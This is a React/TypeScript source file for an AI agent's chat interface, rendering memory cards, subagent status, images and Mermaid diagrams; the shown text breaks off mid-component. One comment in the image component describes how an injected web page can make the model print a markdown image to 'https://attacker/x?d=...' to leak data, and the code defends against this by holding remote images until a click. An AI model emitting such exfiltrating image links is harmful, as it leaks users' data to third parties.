import { Fragment, createContext, memo, useCallback, useContext, useEffect, useId, useMemo, useRef, useState, type ReactNode } from "react";
import { createPortal } from "react-dom";
import { api, jobsApi, learnApi, type LearnedItem } from "../lib/api";
import { tr, useLang, type Lang } from "../lib/i18n";
import { useShowReasoning, useToolsView } from "../lib/uiPrefs";
import {
  Activity,
  AlertTriangle,
  Bell,
  BookOpen,
  Bot,
  Brain,
  Check,
  ChevronRight,
  Clock,
  Code2,
  Copy,
  CornerLeftUp,
  Cpu,
  ExternalLink,
  FileDiff,
  FilePen,
  FileText,
  GitBranch,
  Globe,
  Image,
  ImageOff,
  Info,
  LayoutGrid,
  ListTodo,
  MessageCircleQuestionMark,
  Minimize2,
  Network,
  Pencil,
  Search,
  Sparkles,
  Terminal,
  Undo2,
  Webhook,
  Wrench,
  X,
  type LucideIcon,
} from "lucide-react";
import { exitedNonZero, promptHeadline, type Block, type ToolRow } from "../lib/turn";
import { devicesOf, shellView, termsOf, type ShellView, type Terms } from "../lib/shellView";
import { openSession } from "../lib/sessions";
import { DeviceIcon } from "./DeviceTag";
import { ZerithMark } from "./ui";
import { FileLangBadge } from "./FileLangIcon";
import { DiffLines, TurnChanges, rows as diffRows, type Row as DiffRow } from "./Changes";
export { FileLangBadge };
import { highlightCode } from "./highlight";
import {
  hasUnclosedFence,
  parseBlocks,
  parseBlocksCached,
  splitMarkdownChunks,
  splitStableMarkdown,
  type Inline,
  type MdBlock,
} from "./markdown";

function formatLearnedItemText(item: LearnedItem): string {
  if (item.kind === "skill" && item.name) {
    return item.text ? `${item.name}: ${item.text}` : item.name;
  }
  return item.text;
}

/** `/btw`: a pergunta paralela e a resposta, num cartão recolhível que não é
 * mensagem da conversa (nunca volta ao modelo). Aberto quando a resposta chega. */
function BtwNote(props: { btw: NonNullable<Extract<Block, { kind: "note" }>["btw"]> }) {
  const lang = useLang();
  const { question, answer, error, model } = props.btw;
  const [open, setOpen] = useState(true);
  const pending = answer == null && error == null;
  const copyValue = answer ?? error ?? question;
  return (
    <div className={"learned-card btw-card" + (open ? " open" : "")}>
      <div className="learned-head">
        <button
          type="button"
          className="learned-toggle"
          aria-expanded={open}
          onClick={() => setOpen((v) => !v)}
        >
          <MessageCircleQuestionMark size={13} strokeWidth={2} className="learned-icon" aria-hidden />
          <span className="learned-title">{tr(lang, "Pergunta paralela", "Side question")}</span>
          <span className="learned-preview" title={question}>
            {question}
          </span>
        </button>
        <span className="learned-chev" aria-hidden="true" onClick={() => setOpen((v) => !v)}>
          <ChevronRight size={14} strokeWidth={2} className="chev" />
        </span>
      </div>
      {open ? (
        <div className="learned-body btw-body">
          {pending ? (
            <span className="btw-pending">{tr(lang, "pensando…", "thinking…")}</span>
          ) : error != null ? (
            <span className="btw-error">
              {tr(lang, "Não consegui responder: ", "Could not answer: ")}
              {error}
            </span>
          ) : (
            <Markdown text={answer ?? ""} streaming={false} />
          )}
          {!pending ? (
            <div className="btw-foot">
              {model ? (
                <span className="btw-meta">
                  {model} · {tr(lang, "fora da conversa", "off-record")}
                </span>
              ) : (
                <span />
              )}
              <CopyButton text={copyValue} label={tr(lang, "Copiar", "Copy")} />
            </div>
          ) : model ? (
            <span className="btw-meta">
              {model} · {tr(lang, "fora da conversa", "off-record")}
            </span>
          ) : null}
        </div>
      ) : null}
    </div>
  );
}

/** A compaction summary: the agent's note to itself, folded. Opening it
 * shows the text the model reads (section titles are in English, the
 * content in the conversation's language). */
function SummaryNote(props: { text: string }) {
  const lang = useLang();
  const [open, setOpen] = useState(false);
  return (
    <div className={"learned-card" + (open ? " open" : "")}>
      <div className="learned-head">
        <button
          type="button"
          className="learned-toggle"
          aria-expanded={open}
          onClick={() => setOpen((v) => !v)}
        >
          <Info size={13} strokeWidth={2} className="learned-icon" aria-hidden />
          <span className="learned-title">
            {tr(lang, "Resumo automático da conversa", "Automatic conversation summary")}
          </span>
          <span className="learned-preview">
            {tr(
              lang,
              "o início da conversa foi resumido para caber no contexto",
              "the start of the conversation was summarized to fit the context",
            )}
          </span>
        </button>
        <span className="learned-chev" aria-hidden="true" onClick={() => setOpen((v) => !v)}>
          <ChevronRight size={14} strokeWidth={2} className="chev" />
        </span>
      </div>
      {open ? (
        <div className="learned-body">
          <Markdown text={props.text} streaming={false} />
        </div>
      ) : null}
    </div>
  );
}

/** Antigravity-style collapsible card for what the background review saved after a turn. */
function LearnedNote(props: { text: string; items: LearnedItem[] }) {
  const [open, setOpen] = useState(false);
  const [undoneIdx, setUndoneIdx] = useState<Set<number>>(() => new Set());
  const [busyAll, setBusyAll] = useState(false);
  const [busyIdx, setBusyIdx] = useState<Set<number>>(() => new Set());
  const [error, setError] = useState<string | null>(null);

  const total = props.items.length;
  const allUndone = total > 0 && undoneIdx.size >= total;
  const anyBusy = busyAll || busyIdx.size > 0;

  const title = allUndone
    ? "Aprendizado desfeito"
    : total === 1
      ? props.items[0].kind === "skill"
        ? { merge: "Skills juntadas", fix: "Skill corrigida", retire: "Skill desligada" }[
            props.items[0].op as string
          ] ?? "Skill salva"
        : "Memória salva"
      : `${total} aprendizados salvos`;

  const preview =
    props.items
      .map(formatLearnedItemText)
      .filter(Boolean)
      .join(" · ") || props.text.replace(/^Aprendi:\s*/, "");

  const undoOne = async (idx: number) => {
    if (undoneIdx.has(idx) || anyBusy) return;
    setError(null);
    setBusyIdx((prev) => new Set(prev).add(idx));
    try {
      await learnApi.undo(props.items[idx]);
      setUndoneIdx((prev) => new Set(prev).add(idx));
    } catch (e) {
      setError(e instanceof Error ? e.message : String(e));
    } finally {
      setBusyIdx((prev) => {
        const next = new Set(prev);
        next.delete(idx);
        return next;
      });
    }
  };

  const undoAll = async () => {
    if (allUndone || anyBusy) return;
    const remaining = props.items
      .map((_, idx) => idx)
      .filter((idx) => !undoneIdx.has(idx));
    if (!remaining.length) return;
    setError(null);
    setBusyAll(true);
    const succeeded: number[] = [];
    let firstErr: unknown = null;
    try {
      for (const idx of remaining) {
        try {
          await learnApi.undo(props.items[idx]);
          succeeded.push(idx);
        } catch (err) {
          if (firstErr == null) firstErr = err;
        }
      }
      if (succeeded.length > 0) {
        setUndoneIdx((prev) => {
          const next = new Set(prev);
          for (const idx of succeeded) next.add(idx);
          return next;
        });
      }
      if (firstErr != null) {
        setError(firstErr instanceof Error ? firstErr.message : String(firstErr));
      }
    } finally {
      setBusyAll(false);
    }
  };

  return (
    <div className={"learned-card" + (open ? " open" : "") + (allUndone ? " undone" : "")}>
      <div className="learned-head">
        <button
          type="button"
          className="learned-toggle"
          aria-expanded={open}
          onClick={() => setOpen((v) => !v)}
        >
          <Sparkles size={13} strokeWidth={2} className="learned-icon" aria-hidden />
          <span className="learned-title">{title}</span>
          {preview ? (
            <span className="learned-preview" title={preview}>
              {preview}
            </span>
          ) : null}
        </button>
        {!allUndone ? (
          <button
            type="button"
            className="learned-undo"
            onClick={(e) => {
              e.stopPropagation();
              void undoAll();
            }}
            disabled={anyBusy}
            title={error ?? "Apagar o que foi aprendido neste turno"}
          >
            <Undo2 size={12} strokeWidth={2} aria-hidden />
            <span>Desfazer</span>
          </button>
        ) : null}
        <span
          className="learned-chev"
          aria-hidden="true"
          onClick={() => setOpen((v) => !v)}
        >
          <ChevronRight size={14} strokeWidth={2} className="chev" />
        </span>
      </div>
      {open ? (
        <div className="learned-body">
          {props.items.map((item, idx) => {
            const isUndone = undoneIdx.has(idx);
            const isBusy = busyAll || busyIdx.has(idx);
            const kindLabel = item.kind === "skill" ? "Skill" : "Memória";
            const opLabel =
              { merge: " · junção", fix: " · correção", retire: " · desligada", update: " · update", patch: " · patch" }[
                item.op as string
              ] ?? "";
            const itemText = formatLearnedItemText(item);
            return (
              <div key={idx} className={"learned-item" + (isUndone ? " undone" : "")}>
                <span className="learned-badge">
                  {kindLabel}
                  {opLabel}
                </span>
                <span className={"learned-item-text" + (isUndone ? " undone" : "")}>
                  {itemText}
                </span>
                {isUndone ? (
                  <span className="learned-item-done">Desfeito</span>
                ) : (
                  <button
                    type="button"
                    className="learned-undo"
                    onClick={() => void undoOne(idx)}
                    disabled={isBusy}
                    title="Desfazer este item"
                  >
                    <Undo2 size={12} strokeWidth={2} aria-hidden />
                    <span>Desfazer</span>
                  </button>
                )}
              </div>
            );
          })}
        </div>
      ) : null}
      {error ? (
        <p className="learned-error" role="alert">
          {error}
        </p>
      ) : null}
    </div>
  );
}

function shortSubagentModel(raw: string): string {
  const idx = raw.indexOf(":");
  return idx > 0 ? raw.slice(idx + 1) : raw;
}

function splitSubagentName(raw: string): { role: string; title: string } {
  const colon = raw.indexOf(":");
  if (colon <= 0) return { role: "agente", title: raw.trim() };
  return {
    role: raw.slice(0, colon).trim(),
    title: raw.slice(colon + 1).trim(),
  };
}

type SubagentBlock = Extract<Block, { kind: "subagent" }>;

/** "45 s", "4 min", "1 h 12 min": how long a finished child took. */
function childDuration(ms: number): string {
  const s = Math.round(ms / 1000);
  if (s < 60) return `${s} s`;
  const m = Math.round(s / 60);
  if (m < 60) return `${m} min`;
  return `${Math.floor(m / 60)} h ${m % 60} min`;
}

/** The line a finished child's card shows closed: the first line of its
 * report after the `Estado:` line (which the label already says). */
function resultLine(summary: string): string {
  return (
    summary
      .split("\n")
      .map((l) => l.replace(/^[#>*\s-]+/, "").trim())
      .find((l) => l && !/^estado\s*:/i.test(l) && !/^\[/.test(l)) ?? ""
  );
}

const SubagentRowItem = memo(function SubagentRowItem({ block }: { block: SubagentBlock }) {
  const lang = useLang();
  const [open, setOpen] = useState(false);
  const [stopping, setStopping] = useState(false);
  const { role, title } = splitSubagentName(block.name);
  const st =
    block.state === "running" ||
    block.state === "done" ||
    block.state === "failed" ||
    block.state === "limited" ||
    block.state === "cancelled" ||
    block.state === "stalled" ||
    block.state === "timed_out"
      ? block.state
      : "done";
  // A finished child said nothing on its card: no label, no time, no result,
  // only a stopped spinner (reported in a long project chat).
  const took =
    st !== "running" && block.updatedAt > block.startedAt
      ? childDuration(block.updatedAt - block.startedAt)
      : "";
  const result = st !== "running" ? resultLine(block.summary ?? "") : "";
  const changes = block.changes ?? [];
  const files = new Set(changes.map((change) => change.path)).size;
  const hasDetails = block.steps.length > 0 || Boolean(block.summary) || files > 0;
  const modelLabel = block.model ? shortSubagentModel(block.model) : "";
  const displayName = title || role;

  return (
    <div className={`subagent-item ${st}` + (open ? " open" : "")}>
      <div className="subagent-item-row">
        <button
          type="button"
          className="subagent-item-head"
          disabled={!hasDetails}
          aria-expanded={hasDetails ? open : undefined}
          onClick={() => hasDetails && setOpen((v) => !v)}
        >
          <span className={`subagent-item-icon ${st}`} aria-hidden>
            <LayoutGrid size={13} strokeWidth={1.85} />
          </span>
          {role && role !== "agente" && title ? (
            <span className="subagent-item-role">{role}</span>
          ) : null}
          <span className="subagent-item-name" title={block.name}>
            {displayName}
          </span>
          {modelLabel ? (
            <span className="subagent-item-model" title={block.model}>
              {modelLabel}
            </span>
          ) : null}
          {st === "done" ? (
            <span className="subagent-item-ok">
              <Check size={12} strokeWidth={2.25} aria-hidden />
              {tr(lang, "concluído", "done")}
              {took ? ` · ${took}` : ""}
            </span>
          ) : st === "timed_out" ? (
            <span className="subagent-item-err">
              {tr(lang, "tempo esgotado", "out of time")}
              {took ? ` · ${took}` : ""}
            </span>
          ) : st === "failed" ? (
            <span className="subagent-item-err">{tr(lang, "falhou", "failed")}</span>
          ) : st === "stalled" ? (
            <span className="subagent-item-err">
              {tr(lang, "travou", "stalled")}
            </span>
          ) : st === "limited" ? (
            <span className="subagent-item-muted">{tr(lang, "limite atingido", "step limit")}</span>
          ) : st === "cancelled" ? (
            <span className="subagent-item-muted">{tr(lang, "cancelado", "cancelled")}</span>
          ) : null}
          {files > 0 ? (
            <span className="subagent-item-muted">{files} {files === 1 ? tr(lang, "arquivo", "file") : tr(lang, "arquivos", "files")}</span>
          ) : null}
          {hasDetails ? (
            <ChevronRight size={13} strokeWidth={2} className="chev" />
          ) : null}
        </button>
        {st === "running" ? (
          <button
            type="button"
            className="subagent-stop"
            disabled={stopping}
            title={tr(
              lang,
              "Parar este subagente; o que ele já fez volta para a conversa",
              "Stop this subagent; work done so far returns to the chat",
            )}
            onClick={() => {
              setStopping(true);
              void jobsApi.stopSubagent(block.id).catch(() => setStopping(false));
            }}
          >
            {stopping ? tr(lang, "Parando…", "Stopping…") : tr(lang, "Parar", "Stop")}
          </button>
        ) : null}
      </div>
      {st === "running" && block.summary && !open ? (
        <div className="subagent-item-live" title={block.summary}>
          {block.summary}
        </div>
      ) : null}
      {st !== "running" && result && !open ? (
        <div className="subagent-item-live subagent-item-result" title={result}>
          {result}
        </div>
      ) : null}
      {open && hasDetails ? (
        <div className="subagent-item-body">
          {changes.length > 0 ? (
            <div className="subagent-file-changes">
              <strong>{tr(lang, "Edições registradas", "Recorded edits")}</strong>
              {changes.map((change, idx) => {
                const label = change.kind === "created"
                  ? tr(lang, "Criado", "Created")
                  : change.kind === "deleted"
                    ? tr(lang, "Removido", "Deleted")
                    : tr(lang, "Editado", "Edited");
                return (
                  <details key={idx}>
                    <summary>{label} · <code>{change.path}</code></summary>
                    {change.diff ? <pre>{change.diff}</pre> : (
                      <p>{tr(lang, "Sem prévia textual para esta alteração.", "No text preview for this edit.")}</p>
                    )}
                  </details>
                );
              })}
            </div>
          ) : null}
          {block.steps.length > 0 ? (
            <>
              <ul className="subagent-steps">
                {block.steps.map((s, idx) => (
                  <li key={idx}>
                    <Markdown text={s} streaming={false} />
                  </li>
                ))}
              </ul>
              {block.summary &&
              block.summary.trim() !==
                block.steps[block.steps.length - 1]?.trim() ? (
                <Markdown className="subagent-summary" text={block.summary} streaming={false} />
              ) : null}
            </>
          ) : (
            <Markdown className="subagent-summary" text={block.summary ?? ""} streaming={false} />
          )}
        </div>
      ) : null}
    </div>
  );
});

const SubagentGroup = memo(function SubagentGroup({ blocks }: { blocks: SubagentBlock[] }) {
  const lang = useLang();
  const runningCount = useMemo(
    () => blocks.filter((b) => b.state === "running").length,
    [blocks],
  );
  const failedCount = useMemo(
    () => blocks.filter((b) => b.state === "failed").length,
    [blocks],
  );
  const limitedCount = blocks.filter((b) => b.state === "limited").length;
  const cancelledCount = blocks.filter((b) => b.state === "cancelled").length;
  const stalledCount = blocks.filter((b) => b.state === "stalled").length;
  const hasRunning = runningCount > 0;
  const [userOpen, setUserOpen] = useState<boolean | null>(null);
  const prevRunningRef = useRef(hasRunning);

  useEffect(() => {
    if (prevRunningRef.current !== hasRunning) {
      prevRunningRef.current = hasRunning;
      setUserOpen(null);
    }
  }, [hasRunning]);

  const open = userOpen ?? (hasRunning || limitedCount > 0 || failedCount > 0 || stalledCount > 0);
  const count = blocks.length;
  const heading = hasRunning
    ? count === 1
      ? tr(lang, "Subagente em andamento", "Subagent in progress")
      : tr(lang, `Iniciou ${count} subagentes`, `Started ${count} subagents`)
    : count === 1
      ? tr(lang, "1 subagente", "1 subagent")
      : tr(lang, `${count} subagentes`, `${count} subagents`);

  return (
    <div
      className={
        "subagent-group" +
        (open ? " open" : "") +
        (hasRunning ? " live" : "")
      }
    >
      <button
        type="button"
        className="subagent-group-head"
        aria-expanded={open}
        onClick={() => setUserOpen(!open)}
      >
        {hasRunning ? <span className="activity-live-dot" aria-hidden /> : null}
        <span className="subagent-group-title">{heading}</span>
        {limitedCount > 0 ? (
          <span className="subagent-item-muted">{tr(lang, `${limitedCount} parciais`, `${limitedCount} partial`)}</span>
        ) : null}
        {cancelledCount > 0 ? (
          <span className="subagent-item-muted">{tr(lang, `${cancelledCount} cancelados`, `${cancelledCount} cancelled`)}</span>
        ) : null}
        {failedCount > 0 ? (
          <span className="activity-flag fail">
            <AlertTriangle size={12} strokeWidth={2} aria-hidden />
            <span>
              {failedCount === 1
                ? tr(lang, "1 erro", "1 error")
                : tr(lang, `${failedCount} erros`, `${failedCount} errors`)}
            </span>
          </span>
        ) : null}
        {stalledCount > 0 ? (
          <span className="activity-flag fail">
            <AlertTriangle size={12} strokeWidth={2} aria-hidden />
            <span>
              {stalledCount === 1
                ? tr(lang, "1 travado", "1 stalled")
                : tr(lang, `${stalledCount} travados`, `${stalledCount} stalled`)}
            </span>
          </span>
        ) : null}
        <ChevronRight size={14} strokeWidth={2} className="chev" />
      </button>
      {open ? (
        <div className="subagent-group-body">
          {blocks.map((block) => (
            <SubagentRowItem key={block.id} block={block} />
          ))}
        </div>
      ) : null}
    </div>
  );
});

const isWeb = (src: string) => /^(https?:|data:)/i.test(src);
const USER_IMG = /^!\[([^\]\n]*)\]\(<([^>\n]+)>\)\s*$/gm;
/** The picture a tool attached for the model (first `![…](<path>)`). */
const TOOL_IMG = /!\[[^\]\n]*\]\(<([^>\n]+)>\)/;

/** Full-window view of one image; Esc or a click outside closes it. Rendered
 * on `document.body`: each message has `content-visibility: auto` (paint
 * containment), which makes it the box a `position: fixed` child is placed
 * in and clipped to, so the view opened inside the message as an invisible
 * blurred layer and the image never showed. */
function Lightbox({ src, url, alt, onClose }: { src: string; url: string; alt: string; onClose: () => void }) {
  const root = useRef<HTMLDivElement>(null);
  const closeBtn = useRef<HTMLButtonElement>(null);
  useEffect(() => {
    const back = document.activeElement as HTMLElement | null;
    closeBtn.current?.focus();
    return () => back?.focus?.();
  }, []);
  useEffect(() => {
    const onKey = (e: KeyboardEvent) => {
      if (e.key === "Escape") return onClose();
      if (e.key !== "Tab" || !root.current) return;
      // Keep Tab inside the dialog.
      const items = [...root.current.querySelectorAll<HTMLElement>("button")];
      if (!items.length) return;
      const first = items[0];
      const last = items[items.length - 1];
      const at = document.activeElement;
      if (e.shiftKey && (at === first || !root.current.contains(at))) {
        e.preventDefault();
        last.focus();
      } else if (!e.shiftKey && (at === last || !root.current.contains(at))) {
        e.preventDefault();
        first.focus();
      }
    };
    window.addEventListener("keydown", onKey);
    return () => window.removeEventListener("keydown", onKey);
  }, [onClose]);
  const isHttp = /^https?:/i.test(src);
  const canOpenExternally = isHttp || !isWeb(src);
  const open = () => (isHttp ? void api.openUrl(src) : void api.openImage(src));
  return createPortal(
    <div ref={root} className="lightbox" role="dialog" aria-modal="true" aria-label={alt || "Imagem"} onClick={onClose}>
      <img src={url} alt={alt} onClick={(e) => e.stopPropagation()} />
      <div className="lightbox-bar" onClick={(e) => e.stopPropagation()}>
        <span className="lightbox-name">{alt || (src.startsWith("data:") ? "Imagem" : src.split(/[\\/]/).pop())}</span>
        {canOpenExternally ? (
          <button className="btn btn-sm" onClick={open}>
            <ExternalLink size={14} strokeWidth={2} />
            Abrir fora
          </button>
        ) : null}
        <button ref={closeBtn} className="icon-btn sm" onClick={onClose} aria-label="Fechar" title="Fechar (Esc)">
          <X size={16} strokeWidth={2} />
        </button>
      </div>
    </div>,
    document.body,
  );
}

/** `![alt](src)`: web and data URLs load directly; a local path is read
 * through the core, which only hands back image files. */
function MdImage({ src, alt }: { src: string; alt: string }) {
  // A page the model read can make it print `![](https://attacker/x?d=...)`:
  // loading that by itself is a zero-click ping (or a leak in the query). A
  // remote image therefore waits for the click; local files and data: URLs
  // load as before. UNC / protocol-relative paths are always rejected.
  const blockedUnc = src.startsWith("//") || src.startsWith("\\\\") || src.startsWith("/\\");
  const remote = /^https?:/i.test(src);
  const [allowed, setAllowed] = useState(!remote);
  const [url, setUrl] = useState<string | null>(isWeb(src) && !remote ? src : null);
  const [failed, setFailed] = useState<string | null>(blockedUnc ? "caminho UNC recusado" : null);
  const [zoom, setZoom] = useState(false);
  useEffect(() => {
    setAllowed(!remote);
    setUrl(isWeb(src) && !remote ? src : null);
    setFailed(blockedUnc ? "caminho UNC recusado" : null);
    setZoom(false);
  }, [src, remote, blockedUnc]);
  useEffect(() => {
    if (blockedUnc) return;
    if (remote) {
      if (!allowed) return;
      setUrl(src);
      return;
    }
    if (isWeb(src)) return;
    let live = true;
    api
      .readImage(src)
      .then((u) => live && setUrl(u))
      .catch((e) => live && setFailed(String(e)));
    return () => {
      live = false;
    };
  }, [src, remote, allowed, blockedUnc]);
  if (failed) {
    return (
      <span className="md-img-fail" title={failed}>
        <ImageOff size={14} strokeWidth={2} />
        {alt || src}
      </span>
    );
  }
  if (!allowed) {
    let host = src;
    try {
      host = new URL(src).host;
    } catch {
      /* keep the raw text */
    }
    return (
      <button
        type="button"
        className="md-img-pending"
        onClick={() => setAllowed(true)}
        title={src}
      >
        <ImageOff size={14} strokeWidth={2} aria-hidden />
        <span>Imagem de {host}</span>
        <span className="md-img-load">Carregar</span>
      </button>
    );
  }
  if (!url) return <span className="md-img loading" aria-label="Carregando imagem" />;
  if (url.startsWith("data:video/") || /\.(mp4|m4v|webm|mov)$/i.test(src)) {
    return <video className="md-video" src={url} controls preload="metadata" aria-label={alt || "Vídeo"} />;
  }
  return (
    <>
      <button className="md-img" onClick={() => setZoom(true)} title={alt || "Ampliar"}>
        <img src={url} alt={alt} loading="lazy" onError={() => setFailed("não carregou")} />
      </button>
      {zoom ? <Lightbox src={src} url={url} alt={alt} onClose={() => setZoom(false)} /> : null}
    </>
  );
}

// First match wins, so web_search is a Globe before "search" makes it a lens,
// and task_* maps to ListTodo before /agent|task|delegate/.
const TOOL_ICONS: [RegExp, LucideIcon][] = [
  [/^skill/, BookOpen],
  [/^task_|todo/, ListTodo],
  [/^memory/, Brain],
  [/^net_diff$/, FileDiff],
  [/^net_snmp$/, Activity],
  [/^net_api$/, Webhook],
  [/^net_zabbix$/, Bell],
  [/^net_/, Network],
  [/^execute_code$/, Code2],
  [/^view_image$/, Image],
  [/^sleep$/, Clock],
  [/^process$/, Cpu],
  [/web|fetch|http|url|browse/, Globe],
  [/bash|shell|exec|command|terminal_|powershell|remote_shell|monitor/, Terminal],
  [/grep|glob|search|find|repo_map/, Search],
  [/write|edit|patch|replace|create/, FilePen],
  [/read|view|cat|list_dir|lsp|diagnostics/, FileText],
  [/agent|task|delegate/, Bot],
];

/** The icon a tool row (and the approval card) shows for a tool name. */
export function toolIcon(name: string): LucideIcon {
  const n = name.toLowerCase();
  return TOOL_ICONS.find(([re]) => re.test(n))?.[1] ?? Wrench;
}

const ARG_KEYS = [
  "pattern",
  "query",
  "symbol",
  "path",
  "file_path",
  "filePath",
  "command",
  "cmd",
  "url",
  "glob",
  "description",
  "prompt",
  "name",
  "action",
  "host",
  "target",
];

function parseArgs(args: string): unknown {
  try {
    return JSON.parse(args);
  } catch {
    return null;
  }
}

/** The one argument worth reading in a collapsed row: the path, the command… */
function argSummaryFromParsed(parsed: unknown, args: string): string {
  const v = parsed as Record<string, unknown> | null;
  if (v && typeof v === "object") {
    const key = ARG_KEYS.find((k) => typeof v[k] === "string");
    const first = key ? v[key] : Object.values(v).find((x) => typeof x === "string");
    return typeof first === "string" ? first.replace(/\s+/g, " ") : "";
  }
  return args.replace(/\s+/g, " ");
}

function CopyButton({ text, label }: { text: string; label?: string }) {
  const [done, setDone] = useState(false);
  const copy = () =>
    void navigator.clipboard
      ?.writeText(text)
      .then(() => {
        setDone(true);
        setTimeout(() => setDone(false), 1400);
      })
      .catch(() => undefined);
  const name = done ? "Copiado" : (label ?? "Copiar");
  return (
    <button className={"copy-btn" + (done ? " done" : "")} onClick={copy} aria-label={name} title={name}>
      {done ? <Check size={14} strokeWidth={2} /> : <Copy size={14} strokeWidth={2} />}
      {label ? <span>{name}</span> : null}
    </button>
  );
}

function inlines(nodes: Inline[]): ReactNode[] {
  return nodes.map((n, i) => {
    if (typeof n === "string") {
      if (!n.includes("\n")) return n;
      return <Fragment key={i}>{n.split("\n").map((s, j) => (j ? [<br key={j} />, s] : s))}</Fragment>;
    }
    if (n.t === "code") return <code key={i}>{n.v}</code>;
    if (n.t === "img") return <MdImage key={i} src={n.src} alt={n.alt} />;
    if (n.t === "a") {
      return (
        <a key={i} href={n.href} target="_blank" rel="noreferrer noopener">
          {inlines(n.c)}
        </a>
      );
    }
    const Tag = n.t === "b" ? "strong" : n.t === "i" ? "em" : "s";
    return <Tag key={i}>{inlines(n.c)}</Tag>;
  });
}

export const HighlightedCode = memo(function HighlightedCode({
  lang,
  text,
}: {
  lang: string;
  text: string;
}) {
  const tokens = useMemo(() => highlightCode(lang, text), [lang, text]);
  return (
    <>
      {tokens.map((t, idx) =>
        t.cls ? (
          <span key={idx} className={t.cls}>
            {t.text}
          </span>
        ) : (
          <Fragment key={idx}>{t.text}</Fragment>
        ),
      )}
    </>
  );
});

type GraphNode = { id: string; label: string; layer: number; row: number };
type GraphEdge = { from: string; to: string; label: string };

function parseMermaidGraph(src: string): { nodes: GraphNode[]; edges: GraphEdge[] } | null {
  const nodesMap = new Map<string, string>();
  const edges: GraphEdge[] = [];
  const cleanLabel = (raw: string) =>
    raw
      .trim()
      .replace(/^["'[(]+|["'\])]+$/g, "")
      .replace(/\\n/g, " · ");

  const parseEndpoint = (token: string): string => {
    const t = token.trim();
    const m = /^([A-Za-z0-9_.-]+)\s*(?:\[([^\]]+)\]|"([^"]+)"|\(([^)]+)\)|\{([^}]+)\})?/.exec(t);
    if (!m) return t;
    const id = m[1];
    const lbl = m[2] || m[3] || m[4] || m[5];
    if (lbl && !nodesMap.has(id)) {
      nodesMap.set(id, cleanLabel(lbl));
    } else if (!nodesMap.has(id)) {
      nodesMap.set(id, id);
    }
    return id;
  };

  for (const rawLine of src.split("\n")) {
    const line = rawLine.trim();
    if (
      !line ||
      line.startsWith("%%") ||
      /^(graph|flowchart|subgraph|end|style|classDef|class|direction)\b/i.test(line)
    ) {
      continue;
    }
    const edgeMatch =
      /^(.+?)\s*(?:-->|---|==>|-\.->)\s*(?:\|([^|]+)\|\s*)?(.+)$/.exec(line) ||
      /^(.+?)\s*--\s*([^-|>]+?)\s*-->\s*(.+)$/.exec(line);
    if (edgeMatch) {
      const from = parseEndpoint(edgeMatch[1]);
      const edgeLabel = (edgeMatch[2] ?? "").trim();
      const to = parseEndpoint(edgeMatch[3]);
      if (from && to) {
        edges.push({ from, to, label: edgeLabel });
      }
    }
  }

  if (nodesMap.size < 2 || edges.length === 0) return null;

  const inDegree = new Map<string, number>();
  const adj = new Map<string, string[]>();
  for (const id of nodesMap.keys()) {
    inDegree.set(id, 0);
    adj.set(id, []);
  }
  for (const e of edges) {
    inDegree.set(e.to, (inDegree.get(e.to) ?? 0) + 1);
    adj.get(e.from)?.push(e.to);
  }

  const layerMap = new Map<string, number>();
  const queue: string[] = [];
  for (const [id, deg] of inDegree.entries()) {
    if (deg === 0) {
      layerMap.set(id, 0);
      queue.push(id);
    }
  }
  if (queue.length === 0) {
    const first = nodesMap.keys().next().value;
    if (first) {
      layerMap.set(first, 0);
      queue.push(first);
    }
  }
  while (queue.length > 0) {
    const cur = queue.shift()!;
    const curLayer = layerMap.get(cur) ?? 0;
    for (const nxt of adj.get(cur) ?? []) {
      if (!layerMap.has(nxt)) {
        layerMap.set(nxt, Math.min(curLayer + 1, 8));
        queue.push(nxt);
      }
    }
  }
  for (const id of nodesMap.keys()) {
    if (!layerMap.has(id)) layerMap.set(id, 0);
  }

  const byLayer = new Map<number, string[]>();
  for (const [id, l] of layerMap.entries()) {
    const arr = byLayer.get(l) ?? [];
    arr.push(id);
    byLayer.set(l, arr);
  }

  const nodes: GraphNode[] = [];
  for (const [layer, ids] of byLayer.entries()) {
    ids.forEach((id, row) => {
      nodes.push({
        id,
        label: nodesMap.get(id) ?? id,
        layer,
        row,
      });
    });
  }
  return { nodes, edges };
}

function MermaidDiagramBlock({ lang, text }: { lang: string; text: string }) {
  const markerId = `mermaid-arrow-${useId().replace(/[^a-zA-Z0-9_-]/g, "")}`;
  const graph = useMemo(() => parseMermaidGraph(text), [text]);
  const [userView, setUserView] = useState<"diagram" | "code" | null>(null);
  const view = userView ?? (graph ? "diagram" : "code");

  if (!graph) {
    return (
      <div className="md-code">
        <div className="md-code-bar">
          <span>{lang || "mermaid"}</span>
          <CopyButton text={text} label="Copiar" />
        </div>
        <pre>
          <code>
            <HighlightedCode lang={lang} text={text} />
          </code>
        </pre>
      </div>
    );
  }

  const maxLayer = Math.max(...graph.nodes.map((n) => n.layer), 0);
  const maxRow = Math.max(...graph.nodes.map((n) => n.row), 0);
  const colW = 210;
  const rowH = 74;
  const nodeW = 164;
  const nodeH = 42;
  const padX = 28;
  const padY = 24;
  const width = Math.max(420, (maxLayer + 1) * colW + padX * 2);
  const height = Math.max(130, (maxRow + 1) * rowH + padY * 2);
  const pos = new Map<string, { x: number; y: number }>();
  for (const n of graph.nodes) {
    pos.set(n.id, {
      x: padX + n.layer * colW,
      y: padY + n.row * rowH,
    });
  }

  return (
    <div className="md-code">
      <div className="md-code-bar">
        <span>{lang} · topologia</span>
        <div style={{ display: "flex", gap: 6, alignItems: "center" }}>
          <button
            type="button"
            className="copy-btn"
            onClick={() => setUserView(view === "diagram" ? "code" : "diagram")}
          >
            <span>{view === "diagram" ? "Ver código" : "Ver diagrama"}</span>
          </button>
          <CopyButton text={text} label="Copiar" />
        </div>
      </div>
      {view === "diagram" ? (
        <div style={{ overflowX: "auto", padding: "12px 8px" }}>
          <svg
            width={width}
            height={height}
            viewBox={`0 0 ${width} ${height}`}
            role="img"
            aria-label="Diagrama de topologia Mermaid"
          >
            <defs>
              <marker
                id={markerId}
                viewBox="0 0 10 10"
                refX="9"
                refY="5"
                markerWidth="6"
                markerHeight="6"
                orient="auto-start-reverse"
              >
                <path d="M 0 1 L 10 5 L 0 9 z" fill="currentColor" opacity="0.65" />
              </marker>
            </defs>
            {graph.edges.map((e, idx) => {
              const p1 = pos.get(e.from);
              const p2 = pos.get(e.to);
              if (!p1 || !p2) return null;
              const x1 = p1.x + nodeW;
              const y1 = p1.y + nodeH / 2;
              const x2 = p2.x;
              const y2 = p2.y + nodeH / 2;
              const mx = (x1 + x2) / 2;
              const my = (y1 + y2) / 2 - 6;
              return (
                <g key={idx}>
                  <line
